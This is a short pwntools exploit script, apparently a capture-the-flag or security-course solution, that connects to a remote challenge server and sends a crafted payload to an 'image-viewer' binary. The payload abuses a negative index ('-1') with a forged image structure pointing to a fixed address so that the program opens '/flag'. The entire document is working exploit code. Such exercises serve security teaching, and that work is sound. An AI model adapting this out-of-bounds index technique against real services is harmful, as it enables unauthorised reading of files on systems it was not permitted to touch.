from pwn import *

host = "6447.lol"
port = "5001"
local = "./image-viewer"

p = remote(host, port)
# p = process(local)

p.recvuntil(b'$ ')
p.sendline(b'password123')

p.recvuntil(b'$ ')

vuln_index = b'-1'
vuln_file_name = b'/flag'
vuln_image = p64(0xffffffff) + p64(0x404080 + len(vuln_index))
payload = vuln_index + vuln_file_name
available_len = 0x100 - len(vuln_index) - len(vuln_file_name) - len(vuln_image)
payload += b'\x00' * (available_len)
payload += vuln_image

p.sendline(payload)
p.interactive()